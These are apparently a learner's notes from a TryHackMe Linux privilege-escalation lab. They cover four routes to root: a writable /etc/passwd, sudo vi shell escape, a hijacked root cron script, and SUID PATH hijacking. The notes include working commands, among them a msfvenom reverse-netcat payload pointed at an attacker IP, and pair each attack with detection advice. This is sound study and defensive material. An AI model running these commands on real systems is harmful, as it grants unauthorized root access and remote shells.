# Day 11 — Linux Privilege Escalation (TryHackMe)

## What I did
Practiced Linux privilege escalation on a vulnerable lab box (polobox).
Got root four different ways, each a different misconfiguration. For every
vector I also worked out how a defender would detect it. Attacker machine:
TryHackMe AttackBox; target reached over SSH.

## Core idea: privesc is a chain
You rarely jump straight to root. You start as a low-privileged user,
enumerate for misconfigurations, and often chain several steps
(user3 -> user4 -> root). First commands on any box:

```
id                              # who am I, which groups
sudo -l                         # what can I run as root/another user
find / -perm -4000 2>/dev/null  # SUID files
find / -perm -2000 2>/dev/null  # SGID files
cat /etc/crontab                # scheduled jobs (system cron)
find / -writable -type f 2>/dev/null | grep -v /proc
```

The prompt (`user@host`) tells you which machine/user you are on - not the
window title. `command not found` often means "wrong machine", not "no command".

## Vector 1 — Writable /etc/passwd
`/etc/passwd` was `664` (rw-rw-r--) instead of the normal `644`. If you can
write it, you can add your own root user.

```
openssl passwd -1 -salt new 123       # make an MD5 ($1$) hash, salt=new, pw=123
# add a line with UID 0 (root) - hash goes in the password field:
echo 'new:$1$new$<hash>:0:0:root:/root:/bin/bash' >> /etc/passwd
su new                                 # password 123 -> root
```
- Single quotes are mandatory: the hash contains `$`, which the shell would
  expand as variables otherwise.
- `>>` not `>`: `>` would wipe /etc/passwd and break the system.
- Root is given by UID 0, not the name.

**Detect:** `awk -F: '$3==0' /etc/passwd` shows a second UID-0 user; file
integrity monitoring (FIM) on /etc/passwd; abnormal perms (664 vs 644).

## Vector 2 — sudo on a text editor
`sudo -l` showed: `(root) NOPASSWD: /usr/bin/vi`. A program allowed via sudo
that can spawn a shell = root.

```
sudo vi
# inside vi:
:!sh        # runs a shell as root
```
Many sudo-allowed programs can be abused this way (vi, find, less, awk,
python...). Reference: GTFOBins.

**Detect / prevent:** audit sudoers; never grant sudo to programs that can
run commands or spawn shells; least privilege.

## Vector 3 — Writable cron job + reverse shell
`/etc/crontab` ran `*/5 * * * * root /home/user4/Desktop/autoscript.sh` -
every 5 min as root. As user4 (owner) I could overwrite that script.

Reverse shell = the target connects BACK to me (bypasses inbound firewall).
`lhost` is always the ATTACKER's IP.

```
# attacker: generate payload
msfvenom -p cmd/unix/reverse_netcat lhost=<attacker-ip> lport=8888 R
# attacker: start listener (leave running)
nc -lvnp 8888
# target: put payload into the cron script
echo '<payload>' > /home/user4/Desktop/autoscript.sh
# wait up to 5 min -> cron runs it as root -> root shell lands on the listener
```

**Detect:** FIM on cron files/scripts; egress monitoring (a server connecting
OUT to an unknown IP:port is a red flag - this is why you restrict outbound
traffic, not just inbound); EDR on root spawning /bin/sh, nc, mkfifo; audit
for root-run scripts writable by non-root.

## Vector 4 — PATH hijacking
A root SUID binary `script` called another command (`ls`) by its short name,
not full path. The shell finds commands via PATH, left to right, first match
wins - so I plant a fake `ls` that PATH finds first.

I knew `script` called `ls` because running it (before the trap) printed a
file listing in its output - a black-box tell of an internal `ls` call.

```
cd /tmp
echo "/bin/bash" > ls     # fake "ls" that opens a shell
chmod +x ls               # make it executable
export PATH=/tmp:$PATH    # put /tmp first in the search path
# run the SUID binary -> it calls "ls" -> finds /tmp/ls -> bash as root
```

**Why it works / notes:**
- Win signal: prompt turns to `#` (root); `$` = normal user. Hard proof is `id` -> `uid=0`.
- `./script` ran as root (SUID), so the `ls` it called ran with root's hands -> my `/bin/bash` was born as a child of a root process -> root shell. Child inherits the parent's privileges.
- I FIND the hole, I don't create it: the SUID bit + the bare `ls` call are someone else's mistake (setting SUID needs root anyway). All I supply is the fake `ls` + the PATH change.
- "Plant and wait" only works where a ROOT process hits my PATH: a SUID binary I launch myself (it inherits MY PATH), or a root cron/service using a dir I can write to. It does NOT work by waiting for root to type `ls` interactively - root's PATH holds only system dirs I can't write to. That's why privileged code must call commands by absolute path (`/bin/ls`), and `sudo` uses `secure_path`.

**Detect / prevent:** scripts and binaries run as root must call commands by
absolute path (/bin/ls, not ls); monitor PATH changes; audit SUID binaries.

## Key takeaways
- Enumerate first, chain steps, don't brute-force blindly.
- Same skills from both sides: I learned each attack AND how to catch it.
- Reverse shells bypass inbound firewalls -> restrict OUTBOUND traffic too.
- Tools like LinEnum/LinPEAS automate enumeration, but run manual checks
  first so you understand the vector (and OSCP/interviews expect the manual way).
- A privesc artifact in /tmp (fake binary, SUID shell) or a new UID-0 user is
  an IOC a SOC analyst should recognize.
